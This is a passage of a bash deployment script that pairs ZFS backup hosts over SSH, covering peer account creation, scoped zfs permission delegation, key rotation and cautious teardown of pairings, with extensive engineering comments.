                || die "join: '$label' is already paired here from machine $prior_id, and this package names no machine -- it was made by an older deploy.sh, or by a different collector with the same short name. Update the collector and re-run --pair there; nothing was changed."
            [ "$PEER_CONF_INITIATOR_ID" = "$prior_id" ] \
                || die "join: '$label' is already paired here from ANOTHER machine ($prior_id; this package: $PEER_CONF_INITIATOR_ID) -- two collectors with the same short hostname would share one account, one scope and one snapshot family. Rename one of them (its hostname is the label), or remove the old pairing first (deploy.sh --leave=$label). Nothing was changed."
        fi
        # A guided --join rerun may arrive after scope commit. Preserve the
        # relationship-owned grant inventory when republishing the manifest;
        # otherwise the byte-identical scope/hash would correctly skip a
        # redundant grant, but the next narrowing would forget what this
        # relationship is allowed to revoke.
        prior_granted_datasets="${PEER_JOIN_GRANTED_DATASETS:-}"
        if [ -n "${PEER_JOIN_FINGERPRINT:-}" ] && [ "$PEER_JOIN_FINGERPRINT" != "$new_fp" ]; then
            if [ "${PEER_JOIN_ACCOUNT:-}" != "$PEER_CONF_ACCOUNT" ] || [ "${PEER_JOIN_TARGET:-}" != "$PEER_CONF_TARGET" ]; then
                die "manifest for label '$label' already exists with a DIFFERENT account/target ($PEER_JOIN_ACCOUNT/$PEER_JOIN_TARGET vs $PEER_CONF_ACCOUNT/$PEER_CONF_TARGET) -- this looks like a label collision between two unrelated peers, not a rotation. Resolve manually, do not re-run blindly."
            fi
            log "new key for an already-known peer '$label' (rotation) -- adding alongside the existing one"
        fi
    fi

    local account="$PEER_CONF_ACCOUNT"
    local home_dir="/root"
    local account_uid=""
    if [ "$PEER_CONF_AS" != "root" ]; then
        if id "$account" >/dev/null 2>&1; then
            log "account $account already exists, leaving it alone"
        else
            useradd -m -s /bin/bash -c "zfs-snapshot-all peer account for $label" "$account" || die "useradd failed"
            passwd -l "$account" >/dev/null || warn "could not lock password for $account"
            log "created isolated peer account $account"
            new_account_drop_inherited_grants "$account" "/home/$account"
        fi
        home_dir="/home/$account"
        # REV-20260804-040: the durable principal binding --leave needs to
        # revoke correctly after the account (and its NAME) may already be
        # gone. Captured once, here, at the one point this account is known
        # to exist under this exact name -- not re-derived later from
        # whatever `zfs allow` happens to display, which cannot distinguish
        # this relationship's orphan from another one's on the same dataset.
        account_uid=$(id -u "$account")
    fi

    local ssh_dir="$home_dir/.ssh"
    local ak="$ssh_dir/authorized_keys"
    mkdir -p "$ssh_dir"
    chmod 700 "$ssh_dir"
    touch "$ak"
    install_pair_gate "$label" "$account" || die "could not install the pair gate for '$label' -- refusing to install a key line pointing at a gate that is not there"
    write_gated_key_line "$ak" "$new_pub" "$label" || die "could not write $ak -- it is unchanged; see the error above"
    chmod 600 "$ak"
    if [ "$PEER_CONF_AS" != "root" ]; then
        chown -R "$account:$account" "$ssh_dir"
    fi

    # ---- target dataset: created HERE only for push (this host is the
    # receiver in that role). For pull it was already created by --pair.
    # Per the naming convention (<target>/<host-zrodla>/<dataset>), the root
    # to create/allow is target/initiator-label -- the initiator IS the
    # "source host" from this side's point of view in push mode. ----
    local push_dest_root=""
    if [ "$PEER_CONF_ROLE" = "push" ]; then
        push_dest_root="$PEER_CONF_TARGET/${PEER_CONF_INITIATOR_LABEL:-$label}"
        if zfs list -H -o name -- "$push_dest_root" >/dev/null 2>&1; then
            log "target dataset $push_dest_root already exists"
        else
            zfs create -p -- "$push_dest_root" && log "created target dataset $push_dest_root" \
                || die "zfs create -p $push_dest_root failed"
        fi
    fi

    # ---- zfs allow. REV-20260802-033 slice 2 (U1/U2): for a PULL peer this
    # host is the SOURCE, and the choice of what to delegate now belongs to a
    # separate, deliberate act against a scope file the operator edits HERE --
    # see do_commit_scope. --join creates the account and installs the key and
    # stops there: zero zfs permissions, so a package alone (even a hostile
    # one) can never cause a grant. push is unchanged -- this host is the
    # TARGET in that role, delegating its own destination ROOT is not a
    # dataset-selection choice the scope file has any say over, so it still
    # happens right here. Skipped entirely for --as=root, which already has
    # full authority. ----
    if [ "$PEER_CONF_AS" != "root" ]; then
        if [ "$PEER_CONF_ROLE" = "pull" ]; then
            log "no zfs permissions granted yet -- run: ./deploy.sh --commit-scope=$label (after editing $(peer_scope_path "$label"); see lib-scope.sh's header)"
        else
            local perms="receive,create,mount,rollback,canmount"
            zfs allow -u "$account" "$perms" -- "$push_dest_root" || die "zfs allow failed for $push_dest_root"
            log "delegated ($perms) on $push_dest_root to $account (inherited by every dataset received under it)"
        fi
    fi

    # Quoted, and written from values the grammar checks already accepted. This
    # file is read back with `.` by later runs, so it is the second sink for
    # anything the package could smuggle -- belt and braces on purpose.
    # PEER_JOIN_DATASETS survives for now as the package's OWN record of what
    # it asked for (slice 5 makes it optional) -- it is no longer what
    # anything grants from. PEER_JOIN_AS lets do_commit_scope tell a root peer
    # apart from a delegated one without re-deriving it from the account name.
    # REV-20260802-033 slice 9 / U10 condition 3: "za pol roku 'skad sie tu
    # wzielo to konto' musi miec odpowiedz w pliku, nie w czyjejs pamieci".
    # PEER_JOIN_REMOTE_FROM duplicates $label deliberately -- $label is
    # already this manifest's own filename, but this field answers the
    # question without anyone needing to know that convention. The session
    # is captured HERE, on the peer, at the moment --join actually runs --
    # more trustworthy than a claim the collector could make about itself.
    local remote_fields=""
    if [ "$PEER_CONF_REMOTE_JOIN" = "yes" ]; then
        remote_fields=$(cat <<EOF2
PEER_JOIN_REMOTE="yes"
PEER_JOIN_REMOTE_FROM="$label"
PEER_JOIN_REMOTE_AT="$(date '+%Y-%m-%d %H:%M:%S')"
PEER_JOIN_REMOTE_SESSION="${SUDO_USER:-$(whoami)}@$(hostname -s 2>/dev/null || hostname)"
EOF2
)
    fi

    # REV-20260804-038: found live -- the direct `cat > "$mpath"` below used
    # to be unchecked and non-atomic, AFTER the account/key mutations above
    # had already happened. The live campaign hit exactly the failure this
    # allowed: a `set -u` abort mid-heredoc (the missing PEER_CONF_MODE local,
    # fixed in 0131c74) left a ZERO-BYTE manifest on disk while do_join()
    # still printed "Join zakonczony" and returned non-zero -- a real account
    # and trusted key with no durable relationship record, reported as
    # success by everything except the exit code. Fixed by treating the
    # manifest as this function's actual commit point: render to a temp file
    # in the same directory (atomic rename requires that), verify it reads
    # back correctly BEFORE it is trusted, rename, then verify the FINAL path
    # too (a rename landing something else is a different failure class than
    # a bad render, and costs nothing extra to also catch). Any failure past
    # this point returns non-zero, names the account/key that already exist,
    # and states plainly that re-running --join with the same package is safe
    # and repairs it -- never deletes an account or key that may predate this
    # attempt.
    local want_remote=""; [ "$PEER_CONF_REMOTE_JOIN" = "yes" ] && want_remote="yes"
    local partial_msg="PARTIAL ENROLMENT: account '$account' and its authorized key already exist (created above, before this failure) -- the manifest at $mpath was NOT published. Re-running './deploy.sh --join=<same package>' is safe and will repair it (the account/key steps above are already idempotent); do not delete the account or key manually, they may predate this attempt."

    local mtmp
    mtmp=$(mktemp "${mpath}.XXXXXX" 2>/dev/null) || die "join: could not create a manifest temp file next to $mpath -- $partial_msg"
    if ! cat > "$mtmp" <<EOF
# peer pairing manifest (join side) -- managed by deploy.sh --join, do not edit by hand
PEER_JOIN_ROLE="$PEER_CONF_ROLE"
PEER_JOIN_AS="$PEER_CONF_AS"
PEER_JOIN_MODE="$PEER_CONF_MODE"
PEER_JOIN_DATASETS="$PEER_CONF_DATASETS"
PEER_JOIN_REQUESTED="$PEER_CONF_REQUESTED"
PEER_JOIN_TARGET="$PEER_CONF_TARGET"
PEER_JOIN_ACCOUNT="$account"
PEER_JOIN_ACCOUNT_UID="$account_uid"
PEER_JOIN_FINGERPRINT="$new_fp"
PEER_JOIN_GRANTED_DATASETS="$prior_granted_datasets"
PEER_JOIN_INITIATOR_ID="${PEER_CONF_INITIATOR_ID:-$prior_id}"
$remote_fields
EOF
    then
        rm -f "$mtmp"
        die "join: could not write the manifest temp file -- $partial_msg"
    fi
    if ! chmod 0600 "$mtmp"; then
        rm -f "$mtmp"
        die "join: could not chmod the manifest temp file -- $partial_msg"
    fi
    if ! verify_join_manifest "$mtmp" "$PEER_CONF_ROLE" "$PEER_CONF_AS" "$PEER_CONF_MODE" \
            "$PEER_CONF_TARGET" "$account" "$new_fp" "$want_remote" "$account_uid"; then
        rm -f "$mtmp"
        die "join: the rendered manifest failed read-back verification (a field did not match what was intended) -- refused before publication. $partial_msg"
    fi
    if ! mv -f "$mtmp" "$mpath"; then
        rm -f "$mtmp"
        die "join: could not atomically install the manifest at $mpath -- $partial_msg"
    fi
    if ! verify_join_manifest "$mpath" "$PEER_CONF_ROLE" "$PEER_CONF_AS" "$PEER_CONF_MODE" \
            "$PEER_CONF_TARGET" "$account" "$new_fp" "$want_remote" "$account_uid"; then
        die "join: manifest at $mpath failed verification AFTER the atomic rename (should not happen) -- $partial_msg Report this if it recurs."
    fi

    echo
    log "===================================================================="
    log "Join finished for peer '$label' (account: $account, role: $PEER_CONF_ROLE)."
    [ "$PEER_CONF_REMOTE_JOIN" = "yes" ] && log "Entry created REMOTELY from collector '$label' (--join-remotely) -- recorded in the manifest."
    if [ "$PEER_CONF_AS" != "root" ] && [ "$PEER_CONF_ROLE" = "pull" ]; then
        [ -n "$PEER_CONF_MODE" ] \
            && log "Mode '$PEER_CONF_MODE' -- the choice of datasets is made now, on this host."
        guided_join_scope "$label"
    fi
    if [ "${JOIN_SCOPE_DEFERRED:-0}" = 1 ]; then
        log "Join ready. The collector grants the ZFS permissions right after this step (--grant-remotely); cron will be shown and installed by 'zfs-backup.sh activate' on the collector."
    elif [ "$PEER_CONF_ROLE" = "push" ]; then
        # U22 (2026-10-20): przy push cron jest u ZRODLA, nie tutaj -- stary tekst odsylal do activate.
        log "Join and permissions are ready. Cron lives at the source ('$label'): a dst = section in its jobs.<host>.conf and gen-cron.sh --install (README, snapsend.sh section)."
    else
        log "Join and permissions are ready. Cron will be shown and installed by 'zfs-backup.sh activate' on the collector."
    fi
    log "===================================================================="
}


# Does <dataset> have a snapshot held under the in-flight transfer tag? A
# resumable snapshot/send.py.load cycle holds its own snapshot for exactly as
# long as it needs to retry -- revoking the account's send/hold/release
# permission out from under that would strand the resume with no way to
# release its own hold or finish. Checked per dataset, not recursively: each
# entry in PEER_JOIN_GRANTED_DATASETS is one real dataset (do_commit_scope
# grants per descendant, never via inheritance), so that is also the unit a
# revoke acts on.


# True only when the exact bytes currently visible in LABEL.scope are the bytes
# most recently granted. This is the durable resume point for guided --join:
# a completed rerun must not reopen an editor or re-grant merely because the
# package was submitted again.

# Normal source-side enrolment after do_join publishes the manifest. The old
# --draft-scope/--commit-scope verbs stay available for expert repair, but the
# ordinary operator does not have to discover or sequence them. The proposed
# ACTIVE portion is always shown before the single accept/edit decision.
# WHAT ACCEPTING THIS COSTS, said before the question is asked.
#
# Measured 2026-08-22 on the mandated four-command path of issue #9: the
# collector named only a --target, so this host had nothing to narrow to and
# proposed its whole estate -- 22 datasets including every guest volume. One
# keystroke granted a lab collector snapshot,destroy,send,hold on production
# VM disks, the OpenVPN gateway's among them. The proposal itself was not
# wrong; this IS what the source has. What was wrong is that accepting it cost
# one character while the consequence was delegated destroy rights over
# everything.
#
# So three things happen here, and none of them narrows the proposal -- for a
# Proxmox backup tool the guest volumes usually ARE the payload, and a
# heuristic that hid them would be wrong more often than right:
#   1. say plainly what the collector did NOT ask for;
#   2. state the magnitude before the question, because a human judges
#      "22 datasets, 5.4 TB" faster than a list of 22 names;
#   3. take a consent that cannot be muscle memory. Reflex is the thing that
#      actually fails here -- anyone who means it types the number without effort.
# ONE enumerator, used by BOTH the consent preview and the grant that follows
# it. REV finding F2 on #117: there were two, and they disagreed by design --
# the preview skipped any root whose `zfs list` failed and reported the smaller
# number, then do_commit_scope re-enumerated independently and delegated the
# larger set. The operator consented to a magnitude that was never binding on
# anything. A single implementation cannot drift from itself.
#
# FAIL-CLOSED throughout. Every read that could make the answer smaller than
# the truth is an error, not a zero: an unreadable scope file, a root that
# cannot be listed, a listing that fails mid-way. The old code turned all three
# into silent shrinkage, which is the direction that matters -- under-reporting
# the scope is what buys consent for more than was shown.
#
# On failure the REASON is printed on stdout, where the list would have been,
# and the exit status says which it is. A global would have been the obvious
# choice and is the wrong one: every caller reads this through $( ), so a
# variable set inside dies with the subshell and the refusal arrives with an
# empty explanation -- or, under `set -u`, with an unbound-variable abort
# instead of the message. Found by the discriminating test, not by reading.
#
# Output is deduplicated and sorted so the set is comparable as a string.
# Overlapping roots (rpool and rpool/data) previously counted a dataset twice
# in the preview and once in the grant.





# do_revoke_old -- the ONLY step in this whole feature that removes something.
# Deliberately its own explicit command, only runs mid-rotation, and only ever
# touches the one exact key line recorded at --rotate time.
do_revoke_old() {
    local label="$1" mpath="$2"
    [ -r "$mpath" ] || die "no pairing manifest for '$PEER_HOST' -- nothing to revoke"
    record_load manifest "$mpath"
    [ "${PEER_ROTATING:-no}" = "yes" ] || die "peer '$PEER_HOST' is not mid-rotation (manifest says rotating=no) -- nothing to revoke"

    local keyfile="$PEER_KEY_DIR/${label}_ed25519"
    local newkey="${keyfile}.new"
    [ -f "$newkey" ] || die "expected $newkey from --rotate, not found -- rotation state is inconsistent, resolve manually"
    [ -n "${PEER_PREVIOUS_PUBKEY:-}" ] || die "manifest has no PEER_PREVIOUS_PUBKEY -- cannot safely identify which line to remove, resolve manually"

    local remote_user="${PEER_SAVED_ACCOUNT:-root}"
    log "removing the OLD key from ${remote_user}@${PEER_HOST} using the already-verified NEW key..."
    # The old key's exact content travels over stdin, never embedded in the
    # remote command line -- avoids any shell-quoting risk on either end.
    printf '%s\n' "$PEER_PREVIOUS_PUBKEY" | ssh -i "$newkey" -p "${PEER_SAVED_PORT:-22}" \
        -o BatchMode=yes -o StrictHostKeyChecking=yes "${remote_user}@${PEER_HOST}" \
        'read -r oldline; f=~/.ssh/authorized_keys; grep -vF "$oldline" "$f" > "$f.tmp.$$" && mv "$f.tmp.$$" "$f"' \
        || die "could not remove the old key on the peer over SSH -- did you verify the new key with a dry-run first? Old key left in place, nothing changed."

    rm -f "$keyfile" "${keyfile}.pub"
    mv "$newkey" "$keyfile"
    mv "${newkey}.pub" "${keyfile}.pub"
    # The delegated account's copy still holds the key we just revoked. Refresh
    # it HERE, at the one moment the new key is both proven and promoted --
    # miss this and rotation quietly breaks every job running as that account
    # while root's own path keeps working, which is the worst way to find out.
    if [ -n "${PEER_SAVED_LOCAL_USER:-}" ]; then
        install_local_pairing_files "$keyfile" "$PEER_KEY_DIR/${label}_known_hosts" \
            "$label" "$PEER_SAVED_LOCAL_USER"
    fi
    local new_current; new_current=$(cat "${keyfile}.pub")
    sed -i -e 's/^PEER_ROTATING=.*/PEER_ROTATING=no/' \
           -e "s|^PEER_PREVIOUS_PUBKEY=.*|PEER_PREVIOUS_PUBKEY=''|" \
        "$mpath"
    # PEER_CURRENT_PUBKEY may contain '/' or other sed-hostile characters (it
    # is base64), so it is rewritten with a fresh cat > rather than another
    # sed substitution.
    grep -v '^PEER_CURRENT_PUBKEY=' "$mpath" > "${mpath}.tmp"
    printf "PEER_CURRENT_PUBKEY='%s'\n" "$new_current" >> "${mpath}.tmp"
    mv "${mpath}.tmp" "$mpath"
    log "rotation complete for '$PEER_HOST' -- $keyfile is now the only active key, cron lines referencing it need no change"
}

# Anything still running the pairing key is the one thing --unpair must not
# walk past. Delete the key out from under a live cron line and the relationship
# does not end cleanly -- it turns into a job that fails every night and mails
# about it, which is strictly worse than the pairing it replaced. Checked before
# any state is touched, and refused rather than warned: there is no version of
# "continue anyway" here that leaves the host in a good state.
unpair_assert_no_cron_users() {
    local label="$1" local_user="$2"
    local -a users=(root)
    [ -n "$local_user" ] && users+=("$local_user")
    local u found=0 hits
    for u in "${users[@]}"; do
        hits=$(crontab -l -u "$u" 2>/dev/null \
            | grep -F -e "${label}_ed25519" -e "pairing-${label}_" -e "@${PEER_HOST}:") || true
        [ -n "$hits" ] || continue
        found=1
        warn "crontab of '$u' still uses this pairing:"
        printf '%s\n' "$hits" | while IFS= read -r line; do warn "    $line"; done
    done
    [ "$found" -eq 0 ] && return 0
    # The remedy is stated as an ORDER, because the obvious order does not work
    # and the previous wording prescribed it. Removing the crontab line first is
    # useless -- the config puts it straight back on the next generate -- and
    # stripping the config section then running gen-cron --install fails whenever
    # that section was the last rule, since gen-cron rightly refuses to install a
    # config with no send/prune/monitor rules at all. That is the ordinary shape
    # for a collector tearing down its only client, and following the old text led
    # in a circle (measured live, pve1<->pve2, 2026-08-14).
    die "refusing to unpair '$PEER_HOST' while the lines above still run. On the collector, use 'zfs-backup.sh remove-client <name>'; it removes only this client's owned config sections and updates the shared cron block safely. Expert manual recovery: remove only this relationship's owned sections from the gen-cron config. If any dataset/prune/monitor rules remain, run 'gen-cron.sh -c <config> --install' so the block is replaced with those remaining jobs. Only if zero rules remain, remove the zfs-backup-managed block directly because gen-cron.sh correctly refuses to install an empty ruleset. Removing only the crontab line leaves the config to put it back on the next generate."
}

# Revoking the grant this pairing made does NOT mean the account lost access.
# `zfs allow` is inherited, so a broader grant on any ANCESTOR still covers the
# per-peer root -- and unallowing somebody else's ancestor grant would be well
# outside what --unpair was asked to do. So it is reported instead of touched.
#
# Found live, not by reading: on pve1 the target sat under hdd/backuptest_targets,
# which already had a Local+Descendent grant for the same account from unrelated
# work. --unpair logged "revoked", and the account could still snapshot the
# dataset a second later. "Revoked" was true and misleading at the same time,
# which is the worst kind of accurate log line.
unpair_report_residual_access() {
    local user="$1" dataset="$2"
    local residual
    residual=$(zfs allow "$dataset" 2>/dev/null | awk -v u="$user" '
        /^---- Permissions on /    { ds = $4 }
        $1 == "user" && $2 == u    { if (ds != "") print ds }' | sort -u) || return 0
    [ -n "$residual" ] || return 0
    warn "$user STILL has effective access to $dataset -- inherited from a grant on: $(printf '%s' "$residual" | tr '\n' ' ')"
    warn "that grant predates this pairing and is not ours to remove; if isolation is the point, revoke it manually: zfs unallow -u $user <this dataset>"
}

# do_unpair -- end the relationship on THIS side and print exactly what to run
# on the peer.
#
# Deliberately one-sided, unlike --revoke-old which does reach across. At
# decommission time there is no reason to assume the ssh path still works --
# that is often WHY someone is unpairing -- and creating/deleting an account on
# somebody else's machine over a link that is being torn down is the wrong
# default. The commands are printed with the exact key content so the admin can
# run them from that host's own console and watch them happen.
#
# Never touches received DATA. A backup that outlives the relationship is the
# normal case, not an accident; destroying it would make --unpair the most
# dangerous flag in this script. Same reason /root/.ssh/known_hosts is left
# alone: a pinned host key is our record of who they are, not a grant to them,
# and it may well be relied on by something else on this host by now.
do_unpair() {
    local label="$1" mpath="$2"
    # A MISSING MANIFEST IS THE GOAL STATE, NOT AN ERROR (2026-09-20).
    #
    # This used to `die`, and that closed the only road back. After the pairing
    # artifacts are gone -- the incident of 2026-09-20 deleted a manifest and its
    # keys while the relationship record was still alive -- the operator's way
    # out is "tear it down and pair again", and `remove-client --unpair` is the
    # first half of it. Refusing there because the thing being torn down is
    # already absent left the relationship un-removable and un-repairable: the
    # command failed, the record stayed, the name stayed taken.
    #
    # The CRON GUARD still runs, because "no manifest" says nothing about whether
    # jobs are still using this peer -- that check greps by label and address and
    # needs no manifest. What this branch deliberately does NOT do is delete
    # anything: the key files here are keyed by the peer ADDRESS and may be
    # shared with another live relationship (E57, the same incident), and a
    # teardown that cannot read its own manifest is the last place to be guessing
    # about ownership. Re-pairing rewrites them anyway.
    if [ ! -r "$mpath" ]; then
        warn "no pairing manifest for '$PEER_HOST' on this host (looked for $mpath) -- the pairing state is already gone."
        unpair_assert_no_cron_users "$label" ""
        local _k _left=""
        for _k in "$PEER_KEY_DIR/${label}_ed25519" "$PEER_KEY_DIR/${label}_ed25519.pub" \
                  "$PEER_KEY_DIR/${label}_known_hosts" "$PEER_KEY_DIR/${label}_alias_known_hosts"; do
            [ -e "$_k" ] && _left="$_left $_k"
        done
        if [ -n "$_left" ]; then
            log "key files still on disk and LEFT ALONE (they are keyed by the peer address and another relationship may share them):$_left"
            log "  a fresh --pair with this peer rewrites them; 'clean-relationships.sh --purge=...' is the tool that decides whether they are orphaned."
        fi
        log "nothing left to unpair for '$PEER_HOST' -- this relationship can be removed and paired again."
        return 0
    fi
    record_load manifest "$mpath"

    local local_user="${PEER_SAVED_LOCAL_USER:-}"
    unpair_assert_no_cron_users "$label" "$local_user"

    local keyfile="$PEER_KEY_DIR/${label}_ed25519"
    local rotating="${PEER_ROTATING:-no}"

    # Mid-rotation the peer has TWO keys authorized, so the instructions below
    # must remove both. Handled rather than refused: being unable to tear down
    # until you first finish a rotation you no longer want is a silly place to
    # be stuck.
    [ "$rotating" = "yes" ] && warn "peer '$PEER_HOST' was mid-rotation -- the peer has TWO authorized keys and both are listed below"

    # FOUR files per peer on this side, not three. The fourth is the ALIAS
    # pinned host key -- the copy under HostKeyAlias=zfs-client-<name>, which
    # is the one the generated cron lines actually hand to -k. It was the only
    # one not removed here, and clean-relationships.sh documented that as a
    # standing fact rather than a defect: "only three of them are removed".
    #
    # Found on pve0 2026-09-03, live: a relationship torn down 2026-08-16 left
    # both alias files behind, root's and the delegated account's, for a peer
    # no client record names any more. A sweeper existed for them; nothing
    # stopped them being made.
    rm -f "$keyfile" "${keyfile}.pub" "${keyfile}.new" "${keyfile}.new.pub" \
          "$PEER_KEY_DIR/${label}_known_hosts" \
          "$PEER_KEY_DIR/${label}_alias_known_hosts"
    log "removed the pairing keys and pinned host key for '$PEER_HOST'"

    if [ -n "$local_user" ]; then
        local home_dir; home_dir=$(getent passwd "$local_user" | cut -d: -f6)
        if [ -n "$home_dir" ]; then
            # The account keeps its OWN copies, named the other way round
            # (pairing-<label>_... beside .ssh, not a pairing/ directory), and
            # it keeps an alias copy too. Same omission, same consequence.
            rm -f "$home_dir/.ssh/pairing-${label}_ed25519" \
                  "$home_dir/.ssh/pairing-${label}_known_hosts" \
                  "$home_dir/.ssh/pairing-${label}_alias_known_hosts"
            log "removed $local_user's copies"
        else
            warn "account '$local_user' from the manifest no longer exists -- its copies (if any) were left alone"
        fi
    fi

    # Only the delegation this pairing granted, only on the per-peer root, and
    # only for pull -- for push the receive side was never delegated here.
    if [ "${PEER_SAVED_ROLE:-pull}" = "pull" ] && [ -n "$local_user" ]; then
        local dest_root="${PEER_SAVED_TARGET:-}/$label"
        if [ -n "${PEER_SAVED_TARGET:-}" ] && zfs list -H -o name "$dest_root" >/dev/null 2>&1; then
            if zfs unallow -u "$local_user" "$ZFS_PERMS" "$dest_root" 2>/dev/null; then
                log "revoked $local_user's delegation on $dest_root"
                warn "any prune/monitor job for $dest_root running as $local_user will now fail -- re-grant with: zfs allow -u $local_user $ZFS_PERMS $dest_root"
                unpair_report_residual_access "$local_user" "$dest_root"
            else
                warn "could not revoke the delegation on $dest_root -- check it manually: zfs allow $dest_root"
            fi
        fi
        [ -n "${PEER_SAVED_TARGET:-}" ] && log "DATA LEFT IN PLACE: $dest_root (unpairing ends the relationship, not the backup)"
    fi

    rm -f "$mpath"
    rm -f "/root/scripts/pairing/${label}.conf.suggested" \
          "/root/scripts/pairing/"*"-to-${PEER_HOST}.tgz" \
          "/root/scripts/pairing/"*"-to-${PEER_HOST}-rotate.tgz"
    log "removed the manifest and any leftover package/draft for '$PEER_HOST'"

    local remote_user="${PEER_SAVED_ACCOUNT:-root}"
    # Sanitized the same way do_join sanitizes PEER_CONF_INITIATOR_LABEL --
    # computed here (not just below, next to the manifest-path print) so the
    # pull branch can reference it too.
    local my_label; my_label=$(hostname -s 2>/dev/null || hostname)
    my_label=$(printf '%s' "$my_label" | tr -c 'A-Za-z0-9._-' '-')
    echo
    echo ">>> ===================================================================="
    echo ">>> Local side cleaned up. The rest is on $PEER_HOST -- run it there"
    echo ">>> from the console (not from here: that account and those permissions are theirs, not ours):"
    echo ">>> ===================================================================="
    if [ "${PEER_SAVED_AS:-delegated}" != "delegated" ]; then
        echo "  # the account is root (--as=root), so it stays -- remove only the key:"
        printf '  grep -vF %s ~/.ssh/authorized_keys > /tmp/ak.$$ && mv /tmp/ak.$$ ~/.ssh/authorized_keys\n' \
            "'${PEER_CURRENT_PUBKEY:-<missing from the manifest>}'"
        if [ "$rotating" = "yes" ] && [ -n "${PEER_PREVIOUS_PUBKEY:-}" ]; then
            printf '  grep -vF %s ~/.ssh/authorized_keys > /tmp/ak.$$ && mv /tmp/ak.$$ ~/.ssh/authorized_keys\n' \
                "'${PEER_PREVIOUS_PUBKEY}'"
        fi
        echo "  # remove the manifest created there by --join"
        echo "  rm -f $(peer_manifest_path "$my_label")"
        echo "  # remove the pair-gate state directory created there by --join (only when empty, as --leave does)"
        echo "  rmdir $PAIR_GATE_STATE_DIR/$my_label"
    elif [ "${PEER_SAVED_ROLE:-pull}" = pull ]; then
        # REV-20260804-039 F3: this used to print a manual "zfs unallow ...;
        # userdel" pair here, bounded by PEER_SAVED_DATASETS -- the PAIRING-
        # time list, which is empty for any mode-based client (dataset
        # selection happens later, via --commit-scope). Every mode-based
        # relationship therefore printed ZERO unallow commands, and an
        # operator following them literally ran userdel with no revoke at
        # all -- confirmed live, Gate J: the grant survived as an orphaned
        # numeric-UID entry. --leave reads the PEER's own manifest instead,
        # which has the real granted-dataset list regardless of how it was
        # chosen, revokes by UID before removing the account, AND removes
        # the manifest/scope/hash itself -- no separate rm -f step here.
        echo "  deploy.sh --leave=$my_label"
    else
        # push_dest_root, from the peer's own point of view: do_join computes
        # it as $PEER_CONF_TARGET/$PEER_CONF_INITIATOR_LABEL -- from here,
        # that is this relationship's own PEER_SAVED_TARGET/$my_label.
        local push_dest_root="${PEER_SAVED_TARGET:-<TARGET>}/$my_label"
        echo "  # 1. revoke the ZFS delegation on its own receive target (the dataset STAYS)"
        echo "  zfs unallow -u $remote_user $push_dest_root"
        echo "  # 2. remove the account together with its authorized_keys"
        echo "  userdel -r $remote_user"
        echo "  # 3. remove the manifest created there by --join"
        echo "  rm -f $(peer_manifest_path "$my_label")"
        # #44 (lab pve10 2026-11-26): --join also creates the pair-gate state directory;
        # it stayed behind. rmdir, not rm -rf: a non-empty one holds live state (a
        # disable or pause marker), and --leave refuses to delete that silently too.
        echo "  # 4. remove the pair-gate state directory created there by --join (only when empty, as --leave does)"
        echo "  rmdir $PAIR_GATE_STATE_DIR/$my_label"
    fi
    echo ">>> ===================================================================="
    echo ">>> The key of host $PEER_HOST stays in /root/.ssh/known_hosts -- it is our"
    echo ">>> record of who they are, not a permission for them. If you really"
    echo ">>> want to remove it: ssh-keygen -f /root/.ssh/known_hosts -R $PEER_HOST"
    echo ">>> (this removes ALL entries for that host, not only the one pinned here)."
    echo ">>> ===================================================================="
}

# do_leave <label> -- REV-20260804-039 F3: run on the PEER (this host), tears
# down its side of a pull relationship. --unpair only ever PRINTS these steps
# for an operator to run by hand on the peer console -- this actually runs
# them, bounded strictly by what THIS host's own join manifest recorded, the
# same "never touch what was never a candidate" discipline do_commit_scope's
# revoke-on-narrow already uses.
#
# Found live (REV-20260804-037 Gate J): userdel does NOT touch zfs allow --
# deleting the account first left an orphaned grant under the bare numeric
# UID ("user (unknown: 1001)"), invisible to `zfs allow` by name and a real
# durable-authorization risk if that UID is ever reused. Order matters:
# capture the UID, revoke by UID (works even if userdel already ran and the
# name is gone -- makes a repeated call after a partial failure safe), VERIFY
# nothing remains, only THEN userdel.

# do_draft_config -- best-effort, deliberately conservative. gen-cron.sh's INI
# is template-based ([dataset:X] refers to a [template:tier] this script has
# no way to know), so this does NOT fabricate schedule/retention/tiers -- it
# only lists candidates plus the conventional path/addressing, as
# commented-out stanzas for a human to turn into real [dataset:] sections.
#
# Role-aware since 2026-07-29 (was push-only before): snapget.sh v2.61+
# addresses pull literally (arg1 = the real remote name, never a base), so
# what to list and what field to emit both depend on PEER_SAVED_ROLE.
#   pull -- the peer HOLDS the source. List ITS datasets (unchanged query),
#           emit 'src = user@host:<literal-name>' with the LOCAL path
#           per-peer-nested ($PEER_SAVED_TARGET/$label/<name>) so multiple
#           peers can never collide under one local pool -- this exact shape
#           was impossible before the addressing flip (see
#           project_srcbase_path_composition_limit in memory).
#   push -- the peer HOLDS the target. Listing the peer's datasets would
#           suggest datasets we don't own; list LOCAL ones instead, emit
#           'dst = user@host:base' with THIS host nested under the peer's
#           target ($PEER_SAVED_TARGET/<this-host-label>/<name>), matching
#           the same collision-safe convention from the other direction.
# Splits a dataset listing against the list this pairing actually covers.
#
# Until 2026-07-29 the draft emitted one stanza per dataset the peer could
# see -- and `zfs allow` scopes OPERATIONS, not `zfs list` visibility, so the
# peer sees its whole tree. On real pve2 that was 81 identical-looking
# stanzas of which two were usable; uncommenting any of the other 79 produced
# a config that generates cleanly and fails at 2am with permission denied.
#
# Descendants are covered too (zfs allow is inherited), which is why the useful
# unit to suggest is the granted ROOT plus how many descendants it has -- that
# is exactly the -R decision -- rather than a stanza per descendant.
#
# Sets: DRAFT_ROOTS (name<TAB>descendant-count), DRAFT_MISSING (declared but
# not present on that host), DRAFT_UNCOVERED (present but outside the pairing,
# shallow ones only), DRAFT_DEEPER (how many uncovered ones were too deep to
# be worth printing).
draft_classify() {
    local full="$1" granted="$2"
    declare -ga DRAFT_ROOTS=() DRAFT_MISSING=() DRAFT_UNCOVERED=()
    declare -g DRAFT_DEEPER=0
    local ds n

    # Pure bash `case` matching throughout, deliberately: a dataset name is not
    # a regex, and the per-peer paths this feature invents routinely contain
    # dots (the label is derived from --peer, so 192.168.28.8 is a normal
    # component). Feeding that to grep would make '.' match any character.
    local -a present=() found=()
    while IFS= read -r ds; do [ -n "$ds" ] && present+=("$ds"); done <<< "$full"

    for ds in $granted; do
        n=0
        local seen=0 p
        for p in "${present[@]}"; do
            [ "$p" = "$ds" ] && { seen=1; continue; }
            case "$p" in "$ds"/*) n=$((n + 1)) ;; esac
        done
        if [ "$seen" -eq 1 ]; then
            DRAFT_ROOTS+=("$ds	$n")
        else
            DRAFT_MISSING+=("$ds")
        fi
    done

